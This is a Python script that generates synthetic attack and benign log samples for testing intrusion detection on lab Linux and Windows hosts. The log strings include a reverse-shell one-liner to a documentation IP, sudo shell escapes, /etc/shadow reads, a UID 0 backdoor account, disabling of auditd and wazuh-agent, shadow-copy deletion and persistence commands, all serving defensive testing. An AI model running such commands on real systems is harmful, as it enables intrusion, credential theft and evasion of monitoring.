"""Write the synthetic logs in samples/. No real system or person appears in them.

IP addresses come from the documentation ranges in RFC 5737.
"""
import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "samples"
START = datetime(2026, 12, 28, 10, 0, 0, tzinfo=timezone.utc)
ATTACKER, OFFICE = "203.0.113.50", "198.51.100.7"
_serial = 1000


def at(seconds):
    return START + timedelta(seconds=seconds)


def syslog(seconds, program, message):
    when = at(seconds)
    pid = "" if program == "sudo" else "[2150]"
    return f"{when:%b} {when.day:>2} {when:%H:%M:%S} lab-web01 {program}{pid}: {message}"


def failed(seconds, user, ip=ATTACKER):
    return syslog(seconds, "sshd", f"Failed password for {user} from {ip} port {40000 + seconds} ssh2")


def accepted(seconds, user, ip=ATTACKER):
    return syslog(seconds, "sshd", f"Accepted password for {user} from {ip} port {40000 + seconds} ssh2")


def sudo(seconds, user, command):
    return syslog(seconds, "sudo", f"  {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={command}")


def audit(seconds, key, exe, args=None, path=None, uid=0):
    global _serial
    _serial += 1
    stamp = f"msg=audit({at(seconds).timestamp():.3f}:{_serial}):"
    syscall = 59 if args else 257
    line = (f"type=SYSCALL {stamp} arch=c000003e syscall={syscall} success=yes exit=0 a0=7ffd1 a1=7ffd2 "
            f"a2=7ffd3 a3=0 items=1 ppid=2201 pid=2202 auid=1001 uid={uid} gid={uid} euid={uid} suid={uid} "
            f"fsuid={uid} egid={uid} sgid={uid} fsgid={uid} tty=pts0 ses=4 comm=\"{exe.split('/')[-1]}\" "
            f"exe=\"{exe}\" key=\"{key}\"")
    if args:
        # Same behaviour as auditd: quote simple arguments, hex-encode those with spaces.
        encoded = [a.encode().hex().upper() if " " in a or '"' in a else f'"{a}"' for a in args]
        line += f" type=EXECVE {stamp} argc={len(args)} " + " ".join(f"a{i}={a}" for i, a in enumerate(encoded))
    line += f" type=CWD {stamp}  cwd=\"/root\""
    line += (f" type=PATH {stamp} item=0 name=\"{path or exe}\" inode=1311 dev=08:01 mode=0100644 "
             "ouid=0 ogid=0 rdev=00:00 nametype=NORMAL")
    return line


def sysmon(seconds, event_id, **data):
    return json.dumps({"win": {
        "system": {"providerName": "Microsoft-Windows-Sysmon", "eventID": str(event_id),
                   "channel": "Microsoft-Windows-Sysmon/Operational", "computer": "LAB-WIN01",
                   "severityValue": "INFORMATION", "systemTime": f"{at(seconds):%Y-%m-%dT%H:%M:%S}Z"},
        "eventdata": data}})


def process(seconds, image, command, parent="C:\\Windows\\explorer.exe"):
    return sysmon(seconds, 1, image=image, commandLine=command, parentImage=parent, user="LAB\\student")


SYS32 = "C:\\Windows\\System32\\"
PS = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
RUN = "HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\"
ENCODED = "VwByAGkAdABlAC0ASABvAHMAdAAgACcAbABhAGIAIAB0AGUAcwB0ACcA"  # Write-Host 'lab test'
REV = f"bash -i >& /dev/tcp/{ATTACKER}/4444 0>&1"
BRUTE = [failed(i * 5, "deploy") for i in range(10)]

SAMPLES = {
    "ssh_bruteforce": (BRUTE, [failed(0, "asha", OFFICE), failed(20, "asha", OFFICE)]),
    "ssh_bruteforce_success": (
        BRUTE + [accepted(60, "deploy")],
        [failed(0, "asha", OFFICE), failed(20, "asha", OFFICE), accepted(35, "asha", OFFICE)]),
    "ssh_password_spray": (
        [failed(i * 15, user) for i, user in enumerate(
            ["root", "asha", "deploy", "backup", "ravi", "git", "postgres"])],
        [failed(i * 15, "asha", OFFICE) for i in range(4)]),
    "sudo_shell_escape": (
        [sudo(0, "deploy", "/usr/bin/find . -exec /bin/sh ;"), sudo(9, "deploy", "/usr/bin/vim -c :!/bin/sh")],
        [sudo(0, "asha", "/usr/bin/find /var/log -name *.gz -delete"), sudo(9, "asha", "/usr/bin/vim /etc/hosts")]),
    "shadow_read": (
        [audit(0, "lab_shadow", "/usr/bin/cat", path="/etc/shadow")],
        [audit(0, "lab_shadow", "/usr/bin/sudo", path="/etc/shadow"),
         audit(5, "lab_shadow", "/usr/bin/passwd", path="/etc/shadow")]),
    "cron_persistence": (
        [audit(0, "lab_cron", "/usr/bin/tee", path="/etc/cron.d/update")],
        [audit(0, "lab_cron", "/usr/bin/dpkg", path="/etc/cron.d/sysstat")]),
    "authorized_keys_change": (
        [audit(0, "lab_sshkeys", "/usr/bin/tee", path="/root/.ssh/authorized_keys")],
        [audit(0, "lab_sshkeys", "/usr/bin/ssh", path="/root/.ssh/known_hosts")]),
    "reverse_shell": (
        [audit(0, "lab_exec", "/usr/bin/bash", ["bash", "-c", REV], uid=1001)],
        [audit(0, "lab_exec", "/usr/bin/bash", ["bash", "-c", "ls -la /dev/pts"], uid=1001)]),
    "logging_disabled": (
        [audit(0, "lab_exec", "/usr/bin/systemctl", ["systemctl", "stop", "wazuh-agent"]),
         audit(5, "lab_exec", "/usr/bin/systemctl", ["systemctl", "disable", "--now", "auditd"])],
        [audit(0, "lab_exec", "/usr/bin/systemctl", ["systemctl", "status", "wazuh-agent"]),
         audit(5, "lab_exec", "/usr/bin/systemctl", ["systemctl", "stop", "nginx"])]),
    "admin_group_add": (
        [syslog(0, "usermod", "add 'deploy' to group 'sudo'")],
        [syslog(0, "usermod", "add 'asha' to group 'docker'")]),
    "uid0_account": (
        [syslog(0, "useradd", "new user: name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash")],
        [syslog(0, "useradd", "new user: name=ravi, UID=1005, GID=1005, home=/home/ravi, shell=/bin/bash")]),
    "powershell_encoded": (
        [process(0, PS, f"powershell.exe -NoProfile -EncodedCommand {ENCODED}"),
         process(5, PS, f"powershell -enc {ENCODED}")],
        [process(0, PS, "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\Scripts\\backup.ps1")]),
    "lsass_access": (
        [sysmon(0, 10, sourceImage="C:\\Users\\student\\Downloads\\tool.exe",
                targetImage=SYS32 + "lsass.exe", grantedAccess="0x1010")],
        [sysmon(0, 10, sourceImage=SYS32 + "svchost.exe", targetImage=SYS32 + "lsass.exe", grantedAccess="0x1410"),
         sysmon(5, 10, sourceImage=SYS32 + "Taskmgr.exe", targetImage=SYS32 + "lsass.exe", grantedAccess="0x1000")]),
    "office_child_process": (
        [process(0, SYS32 + "cmd.exe", "cmd.exe /c whoami", WORD)],
        [process(0, SYS32 + "splwow64.exe", "C:\\Windows\\splwow64.exe 8192", WORD)]),
    "shadow_copy_delete": (
        [process(0, SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")],
        [process(0, SYS32 + "vssadmin.exe", "vssadmin.exe list shadows")]),
    "run_key_persistence": (
        [sysmon(0, 13, eventType="SetValue", image=SYS32 + "reg.exe", targetObject=RUN + "Updater",
                details="C:\\Users\\Public\\updater.exe")],
        [sysmon(0, 13, eventType="SetValue", image="C:\\Program Files\\App\\setup.exe", targetObject=RUN + "App",
                details="C:\\Program Files\\App\\app.exe")]),
    "schtask_persistence": (
        [process(0, SYS32 + "schtasks.exe",
                 "schtasks.exe /create /tn Updater /tr C:\\Users\\Public\\updater.exe /sc onlogon")],
        [process(0, SYS32 + "schtasks.exe", "schtasks.exe /query /fo LIST"),
         process(5, SYS32 + "schtasks.exe",
                 "schtasks.exe /create /tn Backup /tr C:\\Scripts\\backup.cmd /sc daily")]),
}

SCENARIO = [accepted(-600, "asha", OFFICE), sudo(-540, "asha", "/usr/bin/apt update")] + BRUTE + [
    accepted(62, "deploy"),
    sudo(140, "deploy", "/usr/bin/find . -exec /bin/sh ;"),
    audit(171, "lab_shadow", "/usr/bin/cat", path="/etc/shadow"),
    audit(230, "lab_sshkeys", "/usr/bin/tee", path="/root/.ssh/authorized_keys"),
    syslog(262, "useradd", "new user: name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash"),
    audit(318, "lab_exec", "/usr/bin/systemctl", ["systemctl", "stop", "wazuh-agent"]),
]


def write(path, lines):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


if __name__ == "__main__":
    for name, (attack, benign) in SAMPLES.items():
        write(OUT / name / "attack.log", attack)
        write(OUT / name / "benign.log", benign)
    write(OUT / "scenario_linux_intrusion.log", SCENARIO)
